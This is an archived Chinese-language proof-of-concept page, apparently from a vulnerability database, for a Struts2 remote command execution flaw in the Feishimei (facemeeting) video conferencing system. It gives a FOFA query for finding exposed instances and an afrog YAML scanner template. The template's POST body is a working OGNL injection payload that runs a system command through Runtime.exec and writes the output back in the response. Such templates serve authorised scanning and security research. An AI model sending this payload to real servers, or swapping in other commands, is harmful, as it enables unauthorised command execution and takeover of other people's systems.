---
title: 'facemeeting-struts2-rce: 飞视美 视频会议系统 Struts2 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 飞视美视频会议系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/facemeeting-struts2-rce.yaml
biupoc_url: https://poc.biu.life/ti/2Ii_aELKhReRliOijURaPiTL_31rTt6mWz4VL50rZ7tZS4zHW4OB6XB-Mcdycqb-ylDq_X-_Y3LYuk-hhFYMhIvbvwUytjJp-NEksahkL2SHwvlcZAM7A_YJP9S-U2CLNcE6m9SadEuf2MUkahk
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%A3%9E%E8%A7%86%E7%BE%8E-%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F-Struts2-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1341565.html
- http://wiki.timlzh.com/PeiQi-Wiki/wiki/webapp/%E9%A3%9E%E8%A7%86%E7%BE%8E/%E9%A3%9E%E8%A7%86%E7%BE%8E%20%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F%20Struts2%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
---

# facemeeting-struts2-rce: 飞视美 视频会议系统 Struts2 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2Ii_aELKhReRliOijURaPiTL_31rTt6mWz4VL50rZ7tZS4zHW4OB6XB-Mcdycqb-ylDq_X-_Y3LYuk-hhFYMhIvbvwUytjJp-NEksahkL2SHwvlcZAM7A_YJP9S-U2CLNcE6m9SadEuf2MUkahk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：飞视美视频会议系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

飞视美（facemeeting）：facemeeting，即飞视美，隶属飞鱼星科技有限公司，坐落在四川成都，以SAAS模式提供国际标准的多媒体通讯服务，为即租即用的全新一代视频会议产品。飞视美专注提供高效、智能的视频会议解决方案，服务中小企业各类会议、协同办公等领域，通过网络进行异地实时的音视频沟通，协助中小企业构建高效、智能的统一通信系统平台。飞视美 视频会议系统存在Struts2远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限。fofa: app="飞视美-视频会议系统"

## PoC

```yaml
id: facemeeting-struts2-rce

info:
  name: 飞视美 视频会议系统 Struts2 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    飞视美（facemeeting）：facemeeting，即飞视美，隶属飞鱼星科技有限公司，坐落在四川成都，以SAAS模式提供国际标准的多媒体通讯服务，为即租即用的全新一代视频会议产品。飞视美专注提供高效、智能的视频会议解决方案，服务中小企业各类会议、协同办公等领域，通过网络进行异地实时的音视频沟通，协助中小企业构建高效、智能的统一通信系统平台。飞视美 视频会议系统存在Struts2远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa: app="飞视美-视频会议系统"
  reference:
    - https://mp.weixin.qq.com/s/mBAaR8bA2eibUgBcLDipfA
  tags: facemeeting,struts2,rce
  created: 2023/11/14

rules:
  r0:
    request:
      method: POST
      path: /confinfoaction!showallConfinfos.action
      body: |
        ('\43_memberAccess.allowStaticMethodAccess')(a)=true&(b)(('\43context[\'xwork.MethodAccessor.denyMethodExecution\']\75false')(b))&('\43c')(('\43_memberAccess.excludeProperties\75@java.util.Collections@EMPTY_SET')(c))&(g)(('\43mycmd\75\'ipconfig /all\'')(d))&(h)(('\43myret\75@java.lang.Runtime@getRuntime().exec(\43mycmd)')(d))&(i)(('\43mydat\75new\40java.io.DataInputStream(\43myret.getInputStream())')(d))&(j)(('\43myres\75new\40byte[51020]')(d))&(k)(('\43mydat.readFully(\43myres)')(d))&(l)(('\43mystr\75new\40java.lang.String(\43myres)')(d))&(m)(('\43myout\75@org.apache.struts2.ServletActionContext@getResponse()')(d))&(n)(('\43myout.getWriter().println(\43mystr)')(d))
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0()
```

独立文件：[`pocs/2025/2025_facemeeting-struts2-rce-飞视美-视频会议系统-struts2-远程命令执行漏洞.yaml`](../../pocs/2025/2025_facemeeting-struts2-rce-飞视美-视频会议系统-struts2-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/facemeeting-struts2-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%A3%9E%E8%A7%86%E7%BE%8E-%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F-Struts2-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1341565.html
- http://wiki.timlzh.com/PeiQi-Wiki/wiki/webapp/%E9%A3%9E%E8%A7%86%E7%BE%8E/%E9%A3%9E%E8%A7%86%E7%BE%8E%20%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F%20Struts2%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
